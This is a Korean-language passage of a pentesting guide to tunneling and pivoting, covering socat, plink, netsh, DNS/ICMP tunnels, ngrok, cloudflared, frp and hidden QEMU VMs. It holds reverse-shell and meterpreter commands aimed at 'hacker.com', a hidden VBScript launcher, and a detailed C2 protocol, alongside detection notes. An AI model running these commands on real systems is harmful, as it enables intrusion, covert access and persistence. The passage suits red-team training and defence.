### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>SSL Socat을 통한 Meterpreter

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

피해자 콘솔에서 마지막 줄 대신 다음 명령을 실행하면 socat에 문서화된 `PROXY` 주소 유형을 사용해 **인증이 필요 없는 프록시**를 경유할 수 있습니다.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socat 터널

**/bin/sh 콘솔**

양쪽에 인증서를 만듭니다. 클라이언트와 서버

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>원격 포트 간 연결

로컬 SSH 포트(22)를 공격자 호스트의 443 포트에 연결합니다

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink는 PuTTY의 명령줄 연결 도구이며, `ssh`와 유사한 SSH 포워딩 옵션을 제공합니다.<sup>[[22]](#references)</sup>

SSH 포트에는 대문자 `-P`를 사용합니다. `-pw`는 호환성을 위해 유지되지만 프로세스 목록에 비밀번호가 노출됩니다. 가능한 경우 키 인증이나 `-pwfile`을 사용하는 것이 좋습니다.<sup>[[22]](#references)[[23]](#references)</sup>

이 바이너리는 피해자 시스템에서 실행되는 SSH 클라이언트이므로 역방향 연결을 위해 SSH 서비스와 포트를 열어 두어야 합니다. 다음 예에서는 `-R`을 사용해 로컬에서 접근할 수 있는 포트를 공격자 시스템으로 포워딩합니다.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### <span class="translation-source-anchor" id="port2port-3"></span>포트 간 연결

영구 `portproxy` 규칙을 만들거나 변경할 때는 호스트에서 필요한 권한을 가진 컨텍스트를 사용하세요. Microsoft 문서에는 아래에서 사용하는 `v4tov4` 추가, 표시, 삭제 형식이 설명되어 있습니다.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>예약된 작업을 통한 `portproxy` 배포

관리자 자격 증명을 사용할 수 있는 경우 원격 작업 스케줄러를 실행해 전용 릴레이를 업로드하지 않고도 기본 포트 포워딩 규칙을 설치할 수 있습니다. 예를 들어, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md)을 사용하면 피벗이 TCP/443에서 수신 대기하고 내부 SMB 서비스로 연결을 중계하도록 할 수 있습니다.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

이 규칙은 영구적으로 유지되므로 `netsh interface portproxy show v4tov4`로 규칙을 열거하고 테스트 후 명시적으로 삭제하세요. `portproxy`는 포워딩만 제공하므로 호스트 방화벽에서도 수신 포트를 허용해야 합니다.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>WinDivert를 이용한 소스 제한 포트 위장

패킷 드라이버를 로드할 관리자 권한이 있으면, Windows 임플란트는 높은 로컬 포트에서 리스너를 유지하면서 선택된 컨트롤러에는 기존 서비스 포트를 사용하는 것처럼 보이게 할 수 있습니다. 보고된 WinDivert 설계에서는 인바운드 필터가 공용 TCP 목적지 포트와 구성된 소스 IP **모두**를 일치시킨 뒤, 목적지를 백도어의 로컬 리스너로 바꾸고 아웃바운드 소스 포트를 공용 서비스 포트로 바꿨습니다. `netsh portproxy` 또는 일반적인 [PortBender 리디렉션](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)과 달리, 이 필터는 다른 소스 주소에서 오는 연결에 대해 공용 포트를 정상 서비스가 계속 사용할 수 있게 합니다.<sup>[[68]](#references)</sup>

임플란트는 리디렉션된 연결에서 `0x11223344`를 확인했으며, 일치하는 세션만 명령 처리 단계에 도달했습니다. 일치하지 않는 세션은 `127.0.0.1:<external_port>`의 실제 서비스로 전달했으므로, 잘못된 트리거가 서비스 중단으로 이어질 필요는 없었습니다. 이 패턴에는 드라이버, 내부 리스너, 소스 필터링, **양방향** 포트 재작성, 그리고 정상적으로 작동하는 대체 경로가 필요합니다. 인바운드 패킷만 재작성하면 응답에서 예상된 외부 포트가 유지되지 않습니다.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP 및 Proxifier

**시스템에 RDP로 액세스할 수 있어야 합니다**.\
다운로드:

SocksOverRDP는 원격 데스크톱 동적 가상 채널을 사용해 기존 RDP 세션을 통해 SOCKS5 연결을 전달합니다. 클라이언트 플러그인은 `127.0.0.1:1080`에서 수신 대기하고 서버 구성 요소는 RDP 대상에서 실행됩니다.<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 바이너리](https://github.com/nccgroup/SocksOverRDP/releases) - 이 도구는 Windows 원격 데스크톱 서비스 기능의 `Dynamic Virtual Channels`(`DVC`)을 사용합니다. DVC는 **RDP 연결을 통해 패킷을 터널링하는** 역할을 합니다.
2. [Proxifier 포터블 바이너리](https://www.proxifier.com/download/#win-tab)

클라이언트 컴퓨터에서 다음과 같이 **`SocksOverRDP-Plugin.dll`** 을 불러옵니다:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

이제 **연결**할 수 있습니다. **피해자**에게 **RDP**로 접속하고 **`mstsc.exe`** 를 사용하면, **프롬프트**가 표시되어 **SocksOverRDP 플러그인이 활성화되었다**고 알리고, **127.0.0.1:1080**에서 **수신 대기**합니다.

**RDP**로 **접속**한 다음 피해자의 컴퓨터에 `SocksOverRDP-Server.exe` 바이너리를 업로드하고 실행합니다:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

이제 사용자 컴퓨터(공격자 측)에서 포트 1080이 수신 대기 중인지 확인합니다:

```
netstat -antb | findstr 1080
```

이제 [**Proxifier**](https://www.proxifier.com/)를 사용해 해당 포트를 통해 트래픽을 프록시할 수 있습니다.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>RDP 가상 채널 헌팅

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling)은 또 다른 RDP 가상 채널 터널이며, 기본 채널 이름은 `rdp2tcp`입니다. 하지만 운영자는 다른 이름을 선택할 수 있습니다.<sup>[[56]](#references)</sup> 채널 생성 및 종료는 `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational`에 이벤트 ID **132**와 **148**로 기록됩니다. `rdp2tcp` 및 드물거나 무작위로 지정된 채널 이름을 찾아 `XPSRD`, `cliprdr`, `Microsoft::Windows::RDS::DisplayControl` 같은 예상 채널과 비교합니다.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Windows GUI 앱을 프록시로 연결하기

[**Proxifier**](https://www.proxifier.com/)를 사용하면 Windows GUI 앱이 프록시를 통해 이동하도록 설정할 수 있습니다.<sup>[[26]](#references)</sup>\
**Profile -> Proxy Servers**에서 SOCKS 서버의 IP 주소와 포트를 추가합니다.\
**Profile -> Proxification Rules**에서 프록시를 적용할 프로그램 이름과 프록시를 적용할 IP로의 연결을 추가합니다. Proxifier 규칙은 애플리케이션, 대상 호스트 및 포트를 기준으로 설정할 수 있습니다.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>NTLM 프록시를 통한 터널링

앞서 언급한 도구인 **Rpivot**은 NTLM 인증 프록시를 통해 트래픽을 중계할 수 있습니다. **OpenVPN**도 인증 파일과 NTLMv2 방식을 설정하면 해당 프록시를 통해 라우팅할 수 있습니다. 이는 프록시 인증을 우회하는 것이 아니라 프록시를 통과하는 방식입니다.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm은 업스트림 NTLM 프록시에 인증하고, 로컬 수신 포트를 열며, 로컬 터널 포트를 대상 서비스에 매핑할 수 있습니다. 그러면 클라이언트가 해당 로컬 포트를 사용할 수 있습니다.<sup>[[29]](#references)</sup>\
예를 들어 이 포트를 443으로 포워딩합니다.

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

이제 예를 들어 피해자 컴퓨터에서 **SSH** 서비스가 포트 443에서 수신 대기하도록 설정하면, 공격자 측 포트 2222를 통해 연결할 수 있습니다.<sup>[[29]](#references)</sup>\
공격자 측에서 포트 2222를 수신 대기하는 동안 localhost:443에 연결하는 **meterpreter**를 사용할 수도 있습니다.<sup>[[29]](#references)</sup>

## YARP

YARP(Yet Another Reverse Proxy)는 Microsoft의 .NET 리버스 프록시 툴킷입니다. 여기에서 확인할 수 있습니다: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS 터널링

### <span class="translation-source-anchor" id="iodine"></span>요오드

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine은 DNS 쿼리를 통해 IPv4 터널을 만들고 TUN 인터페이스를 사용합니다. 문서에 나온 설정을 수행하려면 양쪽에서 해당 인터페이스를 만들 권한이 필요합니다.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS 전송은 직접 TCP를 사용하는 것보다 오버헤드가 크며 일반적으로 속도가 느립니다. 다음 명령을 사용하면 이 터널을 통해 압축된 SSH 연결을 만들 수 있습니다:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**여기에서 다운로드**](https://github.com/iagox86/dnscat2).

Dnscat2는 DNS를 통해 암호화된 명령 및 제어 채널을 설정합니다. 아래 서버 및 클라이언트 명령은 문서에 안내된 사용법을 따릅니다.<sup>[[32]](#references)</sup>

대신 **암호화되지 않은 DNSCat 유출 트래픽** 캡처 파일이 있다면 [DNSCat PCAP 디코딩 및 스트림 복구](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md)를 참조하세요. 해당 포렌식 절차에는 암호화된 터널 설정과는 다른 사전 요구 사항이 있습니다.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**PowerShell에서**

[**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell)을 사용하면 PowerShell에서 dnscat2 클라이언트를 실행할 수 있습니다. README에는 아래에 표시된 `Start-Dnscat2` 매개변수가 설명되어 있습니다.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**dnscat으로 포트 전달**

Dnscat2의 대화형 `listen` 명령은 로컬 리스너를 원격 호스트 및 포트에 연결합니다.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>proxychains DNS 변경

Proxychains-ng는 동적으로 링크된 TCP 연결을 가로채며 UDP나 ICMP는 전달할 수 없습니다. DNS 프록시 기능은 구성할 수 있으므로, 고정된 공용 리졸버를 가정하지 말고 설치된 `proxychains.conf`와 리졸버 헬퍼를 확인하세요. 레거시 `proxyresolv` 스크립트에서는 리졸버를 선택하기 위해 `PROXY_DNS_SERVER`를 사용합니다. 내부 이름을 조회해야 한다면 피벗 지점에서 연결할 수 있는 리졸버를 사용하세요.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Go의 터널

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>사용자 지정 DNS TXT / HTTP JSON C2 (AK47C2)

Storm-2603 행위자는 **이중 채널 C2("AK47C2")** 를 만들었으며, *오직* 아웃바운드 **DNS** 및 **일반 HTTP POST** 트래픽만 악용합니다. 이 두 프로토콜은 기업 네트워크에서 차단되는 경우가 드뭅니다.<sup>[[2]](#references)</sup>

1. **DNS 모드(AK47DNS)**
   • 무작위 5자 세션 ID를 생성합니다(예: `H4T14`).  
   • *작업 요청*에는 `1`을, *결과*에는 `2`를 앞에 붙인 뒤 여러 필드(플래그, 세션 ID, 컴퓨터 이름)를 연결합니다.  
   • 각 필드는 **ASCII 키 `VHBD@H`를 사용해 XOR로 암호화한 다음** 16진수로 인코딩하고 점으로 연결합니다. 마지막에는 공격자가 제어하는 도메인이 붙습니다:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • 요청에는 **TXT** 레코드와 대체 **MG** 레코드에 `DnsQuery()`를 사용합니다.  
   • 응답이 0xFF바이트를 초과하면 백도어가 데이터를 63바이트 단위로 **분할**하고 다음 표식을 삽입합니다:
     `s<SessionID>t<TOTAL>p<POS>` 그러면 C2 서버가 조각의 순서를 복원할 수 있습니다.

2. **HTTP 모드(AK47HTTP)**
   • JSON 봉투를 만듭니다:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • 전체 데이터 블록을 XOR로 `VHBD@H` 처리한 뒤 16진수로 변환하여 **`POST /`** 요청 본문으로 전송하며, 헤더는 `Content-Type: text/plain`입니다.
   • 응답도 같은 인코딩을 따르며 `cmd` 필드는 `cmd.exe /c <command> 2>&1`을 사용해 실행합니다.

블루팀 참고 사항
• 첫 번째 레이블이 긴 16진수이고 항상 드문 도메인 하나로 끝나는 비정상적인 **TXT 쿼리**를 찾아보세요.  
• 고정 XOR 키 뒤에 ASCII 16진수가 이어지는 패턴은 YARA로 쉽게 탐지할 수 있습니다: `6?56484244?484`(16진수로 표현한 `VHBD@H`).  
• HTTP의 경우 본문이 순수 16진수로 구성되고 바이트 수가 짝수인 text/plain POST 요청을 탐지 대상으로 삼으세요.

{{#note}}
각 하위 도메인 레이블은 DNS의 63옥텟 제한을 준수하지만, 프로토콜 규격을 따른다고 해서 은밀해지는 것은 아닙니다. 드문 도메인, 긴 16진수 레이블, 쿼리 양은 여전히 탐지 지표입니다.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMP 터널링

### <span class="translation-source-anchor" id="hans"></span>한스

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans는 TUN 장치와 ICMP 에코 요청을 사용한 IPv4-over-ICMP 터널을 설명합니다. 이 설정에는 인터페이스를 생성할 수 있는 충분한 권한이 필요합니다.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**여기에서 다운로드**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng는 ICMP를 통해 TCP 연결을 전송하며, 프록시, 로컬 리스너, 대상 호스트 및 대상 포트에는 아래에 표시된 `-p`, `-l`, `-r`, `-R` 옵션을 사용합니다.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/)은 보안 터널을 통해 로컬 네트워크 서비스를 온라인에 공개하는 에이전트입니다. CLI에는 HTTP, TCP 및 파일 URL 엔드포인트가 문서화되어 있으며, 출력되는 엔드포인트 호스트 이름은 엔드포인트와 계정에 따라 달라질 수 있습니다.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>설치

- 계정 만들기: https://ngrok.com/signup
- 클라이언트 다운로드:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>기본 사용법

**문서:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_필요한 경우 에이전트는 인증 및 TLS 옵션도 지원합니다.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>TCP 터널링

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>HTTP를 통한 파일 공개

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>HTTP 호출 스니핑

_XSS, SSRF, SSTI 등에 유용합니다 ..._\
독립형 에이전트는 기본적으로 `http://127.0.0.1:4040`에서 HTTP 검사 인터페이스를 제공하며, 이 인터페이스는 HTTP 트래픽용입니다.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>내부 HTTP 서비스 터널링

`--host-header=rewrite` 옵션은 업스트림 HTTP `Host` 헤더를 로컬 서비스에 맞게 다시 씁니다.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>ngrok.yaml 간단한 구성 예제

이 구성은 ngrok Agent Config v2를 사용합니다. 이름이 지정된 터널은 `proto`와 `addr`을 사용하며 `ngrok start`로 시작합니다.<sup>[[42]](#references)</sup> 터널 3개를 엽니다:

- TCP 2개
- /tmp/httpbin/의 정적 파일을 제공하는 HTTP 1개

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft 개발자 터널

Microsoft Dev Tunnels는 Microsoft 릴레이 인프라를 통해 로컬 TCP 기반 서비스를 공개할 수 있습니다. 호스트 CLI는 아웃바운드 터널을 만들고, `devtunnel connect`는 클라이언트에서 호스팅된 포트를 다시 생성합니다. 액세스 제어를 의도적으로 완화하지 않는 한 터널에는 기본적으로 인증이 필요합니다.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

이를 통해 경계에서 새 인바운드 리스너를 열지 않고도 RDP를 `*.devtunnels.ms`를 통해 노출할 수 있습니다. 또한 `rdp2tcp` 같은 RDP 가상 채널 터널과 함께 구성하면 RDP 세션을 임의의 TCP 트래픽을 위한 2단계 피벗으로 만들 수 있습니다.<sup>[[58]](#references)</sup>

헌팅할 때는 Dev Tunnels CLI 실행을 `*.devtunnels.ms`에 대한 DNS/TLS 트래픽 및 예상치 못한 RDP 가상 채널 이벤트와 연관 지어 분석하세요. Microsoft 소유 릴레이를 사용한다는 이유만으로 인증된 터널이 무해한 것은 아닙니다.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared(Cloudflare Tunnel)

Cloudflare Tunnel의 `cloudflared` 커넥터는 아웃바운드 연결을 설정합니다. 게시된 애플리케이션은 HTTP, HTTPS, TCP, SSH, RDP를 라우팅할 수 있으며, 퀵 터널은 HTTP 개발용으로 설계되었습니다.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>퀵 터널 한 줄 명령

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5 오리진(레거시 모드)

레거시 `--socks5` 플래그는 로컬 오리진이 SOCKS5를 사용한다고 `cloudflared`에 알려줍니다. 로컬 SOCKS5 리스너를 생성하는 것은 아닙니다. 관리형 터널의 경우 `originRequest.proxyType: socks`로 SOCKS5 오리진 처리를 구성합니다.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>DNS를 사용하는 지속형 터널

로컬에서 관리하는 터널 구성에서는 아래와 같이 소문자 `tunnel`, `credentials-file`, `url` 키를 사용합니다.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

커넥터 시작:

```bash
cloudflared tunnel run mytunnel
```

커넥터는 아웃바운드 연결을 설정하며 기본적으로 QUIC을 협상하고, 실패하면 HTTP/2로 대체합니다. 모든 배포가 TCP/443을 사용한다고 가정하지 마세요. 배포에 필요한 권한만 부여해 실행하세요.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP(Fast Reverse Proxy)

[`frp`](https://github.com/fatedier/frp)는 **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX, XTCP**를 지원하는 Go 리버스 프록시입니다. XTCP는 성공 여부가 NAT에 따라 달라지는 P2P 홀 펀칭을 사용합니다. **v0.53.0**부터는 **SSH 터널 게이트웨이**로 작동할 수 있어, 대상 호스트에서 `frpc` 바이너리 없이 기본 OpenSSH 클라이언트를 사용할 수 있습니다.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>기존 방식의 역방향 TCP 터널

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>새 SSH 게이트웨이 사용(frpc 바이너리 없음)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

위 명령은 기본 OpenSSH 클라이언트를 사용해 피해자의 포트 **8080**을 **attacker_ip:9000**으로 게시하고, `frps`가 게이트웨이 역할을 합니다.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>STUN 지원 UDP 역방향 연결

UDP 소켓에서 전송한 STUN 바인딩 요청으로 서버 반사 IP 주소와 포트를 알아낼 수 있으며, 주기적인 트래픽은 NAT 바인딩을 유지합니다. 공용 STUN 서버는 임의의 제어 패킷을 릴레이하지 않습니다.<sup>[[60]](#references)</sup>분석된 역방향 연결 설계에서는 동일한 UDP 소켓을 짧은 제어 데이터그램에 사용하고, 그런 다음 트리거가 도착한 뒤 명령을 가져와 실행하기 위해 *별도의 아웃바운드 TCP 연결*을 사용했습니다.<sup>[[59]](#references)</sup>

컨트롤러의 UDP 패킷을 수신하려면 설계상 해당 컨트롤러와 매핑을 공유하고 NAT의 필터링 정책을 충족해야 합니다. 주소 또는 포트에 종속된 필터링은 STUN 서버의 응답은 허용하면서 다른 엔드포인트의 패킷은 차단할 수 있습니다.<sup>[[60]](#references)[[61]](#references)</sup>분석된 백도어의 랑데부 경로는 검증되지 않았으므로, STUN 응답이 성공적으로 도착했다는 사실만으로 제어 채널에 연결할 수 있다고 입증되지는 않습니다.<sup>[[59]](#references)</sup>랑데부 및 릴레이 대체 경로를 명시적으로 지원하는 별도의 프로토콜에 대해서는 [PPPP 카메라 NAT 통과](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport)를 참조하세요.

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>QEMU를 이용한 은밀한 VM 기반 터널

QEMU 사용자 모드 네트워킹은 가상 네트워크에 루트 또는 관리자 권한이 필요하지 않으며, `-netdev user,hostfwd=...`는 TCP, UDP, 또는 UNIX 연결을 호스트에서 게스트로 리디렉션합니다.<sup>[[51]](#references)</sup> TrustedSec은 호스트 중심 EDR이 게스트 내부의 활동을 놓칠 수 있었던 사건에서 Tiny Core QEMU VM과 역방향 SSH 터널 시도를 문서화했습니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>간단한 한 줄 명령

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• 위 명령은 게스트 메모리 256MiB와 qcow2 디스크 이미지를 사용해 **Tiny Core Linux** 게스트를 실행합니다. 디스크 이미지는 RAM 디스크가 아닙니다.
• Windows 호스트의 포트 **2222/tcp**는 게스트 내부의 **22/tcp**로 투명하게 전달됩니다.  
• 공격자 관점에서 대상은 포트 2222만 노출합니다. 이 포트에 도달하는 모든 패킷은 VM에서 실행 중인 SSH 서버가 처리합니다.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>VBScript를 통한 은밀한 실행

TrustedSec은 위에 인용한 사건에서 VBS로 실행되는 QEMU와 Tiny Core 이미지를 관찰했습니다.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

`cscript.exe //B update.vbs`로 스크립트를 실행하면 창이 숨겨집니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>게스트 내부의 지속성

